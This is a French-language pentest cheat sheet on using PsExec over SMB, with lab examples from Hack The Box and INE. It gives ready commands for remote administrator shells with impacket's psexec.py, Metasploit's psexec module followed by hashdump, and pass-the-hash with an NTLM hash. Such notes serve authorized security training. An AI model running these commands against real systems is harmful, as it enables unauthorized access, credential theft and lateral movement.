---
icon: network-wired
---

# PsExec (outil SMB)

> **PsExec** est un outil de la suite Sysinternals de Microsoft, utilisé pour exécuter des commandes ou des programmes à distance sur des ordinateurs Windows. Il permet d'obtenir un accès interactif ou en arrière-plan sur une machine distante, souvent avec des privilèges élevés, sans avoir besoin de se connecter physiquement ou d'utiliser un client RDP. C'est particulièrement utile pour l'administration réseau, les tests de sécurité ou l'automatisation des tâches.

Si nous recevons le message :

> "Signing enabled but not required"

<figure><img src="../../.gitbook/assets/{134CB1AB-2795-486E-8AE1-AE6DF5B80868}.png" alt="" width="563"><figcaption></figcaption></figure>

* Cela signifie que l'authentification peut se faire sans vérification de signature. Autrement dit, une communication non sécurisée est possible, ce qui permet une exploitation potentielle pour l'authentification.

### **PsExec.py**

Voici un exemple de commande pour obtenir un shell interactif avec des privilèges administratifs:

```bash
psexec.py <domaine>/<utilisateur>:<mot_de_passe>@<adresse_ip> cmd.exe
```

```bash
psexec.py active.htb/Administrator:Ticketmaster1968@10.10.10.100 cmd.exe
```

<figure><img src="../../.gitbook/assets/image (2104).png" alt=""><figcaption></figcaption></figure>

### **Exécution à distance de commandes**

Permet de lancer des commandes ou des scripts directement sur une machine distante, sans ouvrir de session utilisateur.

```bash
psexec \\<adresse_ip> -u <utilisateur> -p <mot_de_passe> <commande>
```

```bash
psexec \\192.168.1.100 -u Administrateur -p Password123 cmd /c "ipconfig /all"
```

### **Chargement de fichiers distants**

PsExec permet de copier un fichier local sur la machine distante avant de l'exécuter.

```bash
psexec \\<adresse_ip> -c <chemin_du_fichier>
```

```bash
psexec.py \\192.168.1.100 -c C:\chemin\vers\mon_fichier.exe
```

## Metasploit

**Utilisation de Metasploit pour l'exploitation de SMB avec PsExec**

1. Lancer Metasploit avec le module **exploit/windows/smb/psexec** :

```bash
use exploit/windows/smb/psexec
set RHOSTS demo.ine.local
set SMBUser Administrator
set SMBPass qwertyuiop
exploit
```

<figure><img src="../../.gitbook/assets/{5ED4E413-5254-419B-8A1F-A1F3A64FE137}.png" alt=""><figcaption></figcaption></figure>

Après avoir réussi à obtenir un accès, il est possible de "dumper" les hachages des mots de passe (hashes) :

```bash
hashdump
```

<figure><img src="../../.gitbook/assets/{236A0A77-CDC7-40C4-8C79-392823E8481D}.png" alt=""><figcaption></figcaption></figure>

### **Pass-The-Hash - PsExec**

PsExec peut également être utilisé pour exploiter une attaque **Pass-The-Hash** en fournissant un hash NTLM v2 au lieu d'un mot de passe. Cela permet de se connecter à une machine cible avec des privilèges administratifs. Exemple :

```bash
psexec.py <domaine>/<utilisateur>@<adresse_ip> -hashes :<hash_ntlm>
```

```bash
psexec.py WORKGROUP/Administrator@10.10.10.63 -hashes :e0fb1fb85756c24235ff238cbe81fe00
```

<figure><img src="../../.gitbook/assets/image (894).png" alt=""><figcaption></figcaption></figure>
